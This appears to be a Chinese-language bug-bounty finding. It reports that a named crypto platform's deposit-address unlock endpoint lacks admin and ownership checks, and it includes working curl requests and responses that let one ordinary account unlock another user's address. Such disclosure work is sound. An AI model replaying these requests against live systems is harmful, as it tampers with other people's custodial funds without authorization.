# bitcotoken.com 充值地址解锁接口缺失功能级鉴权（普通用户可跨用户解锁任意充值地址）

## 影响接口与效果
- 入口：`GET https://bitcotoken.com/api/ecosystem/deposit/unlock?address=<任意充值地址>`
- OpenAPI（/swagger.json）中该接口标注为 "administrative unlocking / admin permission required"，
  实测任意自注册普通账号（JWT roleId=55）均可调用并返回 200。
- 三重校验全缺失：无管理员校验、无地址归属校验、甚至无地址存在性校验（不存在的地址也返回成功，仅按地址幂等置位）。
- 接口直接操作托管充值地址的锁定/释放状态，可把他人充值地址从锁定池中释放
  （地址池复用 / 入账归属错配的潜在资金风险；"池复用导致他人充值被记到新用户"的最终影响未实测证实）。

## 前置条件
- 一个自注册的普通前台账号会话 Cookie（`sessionId` 或 `accessToken` 任一即可）。
  注册即发会话，无需邮箱验证：
  ```
  POST /api/auth/register
  Content-Type: application/json
  {"email":"<random>@bitcotoken-test.com","password":"<random>"}
  → 200 {"message":"You have been registered successfully","cookies":{"accessToken":"eyJ...role\":55...","sessionId":"..."}}
  ```
- 无需管理员权限。建议注册 A、B 两个账号做跨用户对照。

## 复现步骤与判据

### 步骤 1：确认自己的托管充值地址（可选，用于准备"他人地址"）
```
GET /api/ecosystem/wallet/BTC
Cookie: sessionId=<B 的会话>
→ 200 {"address":"{\"BTC\":{\"address\":\"18Wdfcv...\"}}","userId":"8d2ca417-..."}
```
判据：拿到 B 的充值地址。

### 步骤 2：普通用户 A 跨用户解锁 B 的充值地址（核心判据）
```
curl -sk --noproxy '*' -H "Cookie: <A 的会话>" \
  "https://bitcotoken.com/api/ecosystem/deposit/unlock?address=1PQMnuD8hpn2D87Nd5RFWYssmy6LPVe3Lc"
```
判据（成立）：
```
{"message":"Address unlocked successfully","address":"1PQMnuD8hpn2D87Nd5RFWYssmy6LPVe3Lc","timestamp":"2026-11-05T10:24:42.338Z"}   [HTTP 200]
```
A 成功解锁 B 的地址 ⇒ 管理员校验与归属校验均缺失。

### 步骤 3：对不存在地址同样成功（证明无存在性校验）
```
curl -sk --noproxy '*' -H "Cookie: <A 的会话>" \
  "https://bitcotoken.com/api/ecosystem/deposit/unlock?address=0x0000000000000000000000000000000000000000"
→ 200 {"message":"Address unlocked successfully","address":"0x0000000000000000000000000000000000000000","timestamp":"2026-11-05T10:23:37.306Z"}
```

### 步骤 4（对照）：匿名调用应 401
```
curl -sk --noproxy '*' "https://bitcotoken.com/api/ecosystem/deposit/unlock?address=0x000...000"
→ {"message":"Authentication Required: Missing session ID","statusCode":401}
```
说明接口只校验"有会话"，不校验角色——即功能级鉴权（BFLA）缺失而非完全未授权。

## 失败时的常见原因
- 返回 401 "Missing session ID"：Cookie 没带上或会话过期，重新注册/登录拿 sessionId 或 accessToken。
- 200 但地址与请求不一致：接口按地址幂等置位，重复调用正常。
- 想证实"池复用→资金错配"未果：实测中 B 钱包在该操作前后地址未变，资金面影响仍属推断，别把它写成已证实。

## 实测来源与佐证
- provenance：平台 worker i7126 于 2026-11-05 10:23–10:24 UTC 在 Windows 执行 `curl --noproxy '*'` 实测；
  A/B 两会话来自同任务已落库的自注册账号。
- 注：B 钱包在该操作前后地址未变，故"地址池复用→资金错配"影响尚为推断，未实测证实。